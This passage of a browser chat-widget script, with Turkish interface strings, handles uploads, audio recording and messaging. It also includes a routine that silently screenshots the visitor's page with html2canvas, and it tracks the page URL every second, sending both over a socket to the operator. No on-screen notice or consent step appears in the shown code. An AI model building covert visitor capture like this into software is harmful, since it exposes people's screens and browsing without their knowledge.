                addMessage({ ...message, isFromAdmin: false }, true);
                event.target.value = '';
                showNotification('Dosya başarıyla gönderildi', 'success');
            } else {
                console.error('File upload failed');
                showNotification('Dosya yüklenirken hata oluştu', 'error');
            }
        } catch (error) {
            console.error('File upload error:', error);
            showNotification('Dosya yüklenirken hata oluştu', 'error');
        }
    }

    // Audio recording handler
    async function handleAudioRecord() {
        const audioBtn = document.getElementById('widget-audio-btn');
        if (!audioBtn) return;
        if (!isRecording) {
            try {
                const stream = await navigator.mediaDevices.getUserMedia({ audio: true });
                mediaRecorder = new MediaRecorder(stream);
                recordedChunks = [];
                mediaRecorder.ondataavailable = (event) => {
                    if (event.data.size > 0) {
                        recordedChunks.push(event.data);
                    }
                };
                mediaRecorder.onstop = async () => {
                    const audioBlob = new Blob(recordedChunks, { type: 'audio/webm' });
                    await uploadAudio(audioBlob);
                    stream.getTracks().forEach(track => track.stop());
                    audioBtn.classList.remove('recording');
                    audioBtn.title = 'Ses Kaydet';
                    isRecording = false;
                };
                mediaRecorder.start();
                isRecording = true;
                audioBtn.classList.add('recording');
                audioBtn.title = 'Kaydı Durdur';
            } catch (error) {
                console.error('Mikrofon erişim hatası:', error);
                showNotification('Mikrofon erişimi reddedildi', 'error');
            }
        } else {
            mediaRecorder.stop();
        }
    }

    // Upload recorded audio
    async function uploadAudio(audioBlob) {
        if (!socket) return;
        const formData = new FormData();
        const audioFile = new File([audioBlob], 'recording.webm', { type: 'audio/webm' });
        formData.append('file', audioFile);
        try {
            const response = await fetch('/api/upload', {
                method: 'POST',
                body: formData
            });
            if (response.ok) {
                const data = await response.json();
                const message = {
                    content: data.url,
                    type: 'audio',
                    timestamp: new Date()
                };
                socket.emit('sendMessage', message);
                addMessage({ ...message, isFromAdmin: false }, true);
                showNotification('Ses kaydı gönderildi', 'success');
            } else {
                console.error('Audio upload failed');
                showNotification('Ses kaydı yüklenirken hata oluştu', 'error');
            }
        } catch (error) {
            console.error('Audio upload error:', error);
            showNotification('Ses kaydı yüklenirken hata oluştu', 'error');
        }
    }

    // Show notification function
    function showNotification(message, type = 'info') {
        const toast = document.createElement('div');
        toast.style.cssText = `
            position: fixed;
            top: 20px;
            right: 20px;
            padding: 12px 20px;
            border-radius: 8px;
            color: white;
            font-weight: 500;
            z-index: 10002;
            transform: translateX(100%);
            transition: transform 0.3s ease;
            ${type === 'success' ? 'background: #10b981;' : ''}
            ${type === 'error' ? 'background: #ef4444;' : ''}
            ${type === 'info' ? 'background: #3b82f6;' : ''}
        `;
        toast.textContent = message;
        document.body.appendChild(toast);
        setTimeout(() => {
            toast.style.transform = 'translateX(0)';
        }, 100);
        setTimeout(() => {
            toast.style.transform = 'translateX(100%)';
            setTimeout(() => {
                if (document.body.contains(toast)) {
                    document.body.removeChild(toast);
                }
            }, 300);
        }, 3000);
    }

    // Send message
    function sendMessage(content) {
        if (!socket || !isConnected || !content.trim() || isBlocked) {
            if (isBlocked) {
                console.warn('Cannot send message: User is blocked');
            } else {
                console.warn('Cannot send message: socket not connected or content empty');
            }
            return;
        }
        const message = {
            content: content.trim(),
            type: 'text',
            timestamp: new Date()
        };
        socket.emit('sendMessage', message);
        addMessage({ ...message, isFromAdmin: false }, true);
    }

    // Handle typing
    function handleTyping() {
        if (!socket || isTyping) {
            console.warn('Cannot emit typing: socket not connected or already typing');
            return;
        }
        isTyping = true;
        socket.emit('typing', { isAdmin: false });
        clearTimeout(typingTimeout);
        typingTimeout = setTimeout(() => {
            isTyping = false;
            socket.emit('stopTyping', { isAdmin: false });
        }, 2000);
    }

    // Setup event listeners
    function setupEventListeners() {
        const chatBubble = document.getElementById('chat-bubble');
        if (chatBubble) {
            chatBubble.addEventListener('click', () => {
                console.log('Chat bubble clicked');
                chatBubble.classList.add('clicked');
                setTimeout(() => {
                    chatBubble.classList.remove('clicked');
                }, 300);
                const chatWindow = document.getElementById('chat-window');
                const infoBubble = document.getElementById('info-bubble');
                const infoModal = document.getElementById('info-modal');
                if (chatWindow) {
                    const isVisible = chatWindow.style.display !== 'none';
                    if (isVisible) {
                        chatWindow.classList.remove('show');
                        setTimeout(() => {
                            chatWindow.style.display = 'none';
                            if (infoBubble) {
                                infoBubble.style.display = 'block';
                            }
                        }, 300);
                    } else {
                        chatWindow.style.display = 'flex';
                        setTimeout(() => {
                            chatWindow.classList.add('show');
                        }, 10);
                        if (infoBubble) {
                            infoBubble.style.display = 'none';
                        }
                        if (infoModal) {
                            infoModal.style.display = 'none';
                        }
                        unreadCount = 0;
                        updateUnreadBadge();
                        scrollToBottom();
                    }
                    console.log('Chat window display set to:', chatWindow.style.display);
                } else {
                    console.error('Chat window not found');
                }
            });
        } else {
            console.error('Chat bubble not found');
        }

        const minimizeBtn = document.getElementById('minimize-chat');
        if (minimizeBtn) {
            minimizeBtn.addEventListener('click', (e) => {
                e.stopPropagation();
                const chatWindow = document.getElementById('chat-window');
                if (chatWindow) {
                    chatWindow.classList.remove('show');
                    setTimeout(() => {
                        chatWindow.style.display = 'none';
                    }, 300);
                    console.log('Chat window minimized');
                }
            });
        }

        const messageInput = document.getElementById('widget-message-input');
        if (messageInput) {
            messageInput.addEventListener('keypress', (e) => {
                if (e.key === 'Enter') {
                    e.preventDefault();
                    sendMessage(messageInput.value);
                    messageInput.value = '';
                }
            });
            messageInput.addEventListener('input', () => {
                handleTyping();
            });
        }

        const imageBtn = document.getElementById('widget-image-btn');
        const audioBtn = document.getElementById('widget-audio-btn');
        const emojiBtn = document.getElementById('widget-emoji-btn');
        const imageInput = document.getElementById('widget-image-input');
        const emojiPicker = document.getElementById('emoji-picker');

        if (imageBtn && imageInput) {
            imageBtn.addEventListener('click', () => {
                imageInput.click();
            });
            imageInput.addEventListener('change', handleFileUpload);
        }

        if (audioBtn) {
            audioBtn.addEventListener('click', handleAudioRecord);
        }

        if (emojiBtn && emojiPicker) {
            emojiBtn.addEventListener('click', () => {
                emojiPicker.style.display = emojiPicker.style.display === 'none' ? 'block' : 'none';
            });
            const emojiOptions = document.querySelectorAll('.emoji-option');
            emojiOptions.forEach(emoji => {
                emoji.addEventListener('click', () => {
                    const messageInput = document.getElementById('widget-message-input');
                    if (messageInput) {
                        messageInput.value += emoji.textContent;
                        messageInput.focus();
                        emojiPicker.style.display = 'none';
                    }
                });
            });
            document.addEventListener('click', (e) => {
                if (!emojiPicker.contains(e.target) && e.target !== emojiBtn) {
                    emojiPicker.style.display = 'none';
                }
            });
        }

        const sendBtn = document.getElementById('widget-send');
        if (sendBtn) {
            sendBtn.addEventListener('click', () => {
                const messageInput = document.getElementById('widget-message-input');
                if (messageInput && messageInput.value.trim()) {
                    sendBtn.style.animation = 'pulse 0.3s cubic-bezier(0.4, 0, 0.2, 1)';
                    setTimeout(() => {
                        sendBtn.style.animation = '';
                    }, 300);
                    sendMessage(messageInput.value);
                    messageInput.value = '';
                    messageInput.focus();
                }
            });
        }

        const vibrateBtn = document.getElementById('widget-vibrate');
        if (vibrateBtn) {
            vibrateBtn.addEventListener('click', () => {
                if (navigator.vibrate) {
                    navigator.vibrate(200);
                }
            });
        }

        const fileBtn = document.getElementById('widget-file');
        if (fileBtn) {
            fileBtn.addEventListener('click', () => {
                const input = document.createElement('input');
                input.type = 'file';
                input.accept = 'image/*,audio/*';
                input.onchange = handleFileUpload;
                input.click();
            });
        }

        const infoBubble = document.getElementById('info-bubble');
        const infoModal = document.getElementById('info-modal');
        const closeInfo = document.getElementById('close-info');

        if (infoBubble && infoModal) {
            infoBubble.addEventListener('click', (e) => {
                e.stopPropagation();
                infoModal.style.display = 'block';
                infoBubble.style.display = 'none';
                console.log('Info modal opened');
            });
        }

        if (closeInfo && infoModal && infoBubble) {
            closeInfo.addEventListener('click', (e) => {
                e.stopPropagation();
                infoModal.style.display = 'none';
                infoBubble.style.display = 'block';
                console.log('Info modal closed');
            });
        }

        document.addEventListener('click', (e) => {
            if (infoModal && infoBubble && 
                !infoModal.contains(e.target) && 
                !infoBubble.contains(e.target) &&
                infoModal.style.display === 'block') {
                infoModal.style.display = 'none';
                infoBubble.style.display = 'block';
            }
        });
    }

    // (Duplicate function removed - using async version above)

    // Take screenshot of current page
    function takeScreenshot() {
        console.log('[DEBUG] takeScreenshot() called');
        try {
            if (typeof html2canvas !== 'undefined') {
                console.log('[DEBUG] html2canvas already loaded');
                // If html2canvas is already loaded, use it
                captureScreenWithHtml2Canvas();
            } else {
                console.log('[DEBUG] Loading html2canvas dynamically...');
                // Load html2canvas dynamically
                const script = document.createElement('script');
                script.src = 'https://cdnjs.cloudflare.com/ajax/libs/html2canvas/1.4.1/html2canvas.min.js';
                script.onload = () => {
                    console.log('[DEBUG] html2canvas loaded successfully');
                    captureScreenWithHtml2Canvas();
                };
                script.onerror = () => {
                    console.error('[DEBUG] Failed to load html2canvas, falling back to basic method');
                    fallbackScreenshot();
                };
                document.head.appendChild(script);
            }
        } catch (error) {
            console.error('[DEBUG] Screenshot error:', error);
            fallbackScreenshot();
        }
    }

    // Capture screen using html2canvas
    function captureScreenWithHtml2Canvas() {
        console.log('[DEBUG] captureScreenWithHtml2Canvas() called');
        console.log('[DEBUG] Document dimensions:', window.innerWidth, 'x', window.innerHeight);
        html2canvas(document.body, {
            allowTaint: true,
            useCORS: true,
            scale: 1.0, // Full resolution for better quality
            width: window.innerWidth,
            height: window.innerHeight,
            scrollX: 0,
            scrollY: 0
        }).then(canvas => {
            console.log('[DEBUG] html2canvas completed, converting to DataURL...');
            const dataURL = canvas.toDataURL('image/jpeg', 0.85);
            console.log('[DEBUG] DataURL created, length:', dataURL.length);
            console.log('[DEBUG] DataURL preview (first 100 chars):', dataURL.substring(0, 100));
            console.log('[DEBUG] Emitting screenshotCaptured event...');
            console.log('[DEBUG] Socket connected before emit:', socket.connected);
            
            const screenshotData = {
                userId: userId,
                screenshot: dataURL,
                timestamp: new Date().toISOString(),
                url: window.location.href,
                dimensions: {
                    width: window.innerWidth,
                    height: window.innerHeight
                }
            };
            
            console.log('[DEBUG] Screenshot data prepared, userId:', screenshotData.userId);
            
            socket.emit('screenshotCaptured', screenshotData, (response) => {
                console.log('[DEBUG] Screenshot emit callback received:', response);
            });
            
            console.log('[DEBUG] Screenshot emit completed');
        }).catch(error => {
            console.error('[DEBUG] html2canvas error:', error);
            console.error('[DEBUG] Error stack:', error.stack);
            fallbackScreenshot();
        });
    }

    // Fallback screenshot method
    function fallbackScreenshot() {
        console.log('[DEBUG] fallbackScreenshot() called');
        // Create a simple page info object instead of actual screenshot
        const pageInfo = {
            url: window.location.href,
            title: document.title,
            timestamp: new Date().toISOString(),
            dimensions: {
                width: window.innerWidth,
                height: window.innerHeight
            },
            userAgent: navigator.userAgent,
            error: 'Screenshot capture not available'
        };
        
        console.log('[DEBUG] Fallback pageInfo:', pageInfo);
        
        socket.emit('screenshotCaptured', {
            userId: userId,
            screenshot: null,
            pageInfo: pageInfo
        }, (response) => {
            console.log('[DEBUG] Fallback emit callback:', response);
        });
        
        console.log('[DEBUG] Fallback screenshot sent');
    }

    // Initialize the chat widget
    async function init() {
        console.log('Chat widget initialization started');
        createChatWidget();
        console.log('Chat widget created (hidden until AutoLoad enabled)');
        try {
            await loadSocketIO();
            console.log('Socket.IO loaded successfully');
            initSocket();
            console.log('Socket initialized');
            setupEventListeners();
            console.log('Event listeners set up');
            
            // Start tracking URL changes
            setInterval(trackUrlChanges, 1000); // Check every second
            
            // Also track browser navigation events
            window.addEventListener('popstate', trackUrlChanges);
            
            // Track when user clicks on links
            document.addEventListener('click', function(e) {
                if (e.target.tagName === 'A' || e.target.closest('a')) {
                    setTimeout(trackUrlChanges, 100);
                }
            });
            
            console.log('URL tracking initialized');
        } catch (error) {
            console.error('Failed to load Socket.IO:', error);
            console.log('Chat widget will remain hidden until AutoLoad enabled');
        }
    }

    // Auto-initialize
    console.log('chat.js loaded');
    if (document.readyState === 'loading') {
        document.addEventListener('DOMContentLoaded', () => {
            console.log('DOMContentLoaded triggered');
            init();
        });
    } else {
        init();
    }

    // Expose global functions
    window.ChatWidget = {
        show: () => {
            const widget = document.querySelector('.chat-widget');
            if (widget) {
                widget.style.display = 'block';
                console.log('Chat widget shown');
            }
        },
        hide: () => {
            const widget = document.querySelector('.chat-widget');
            if (widget) {
                widget.style.display = 'none';
                console.log('Chat widget hidden');
            }
        },
        sendMessage: sendMessage,
        getMessages: () => messages,
        getUserId: () => userId
    };
})();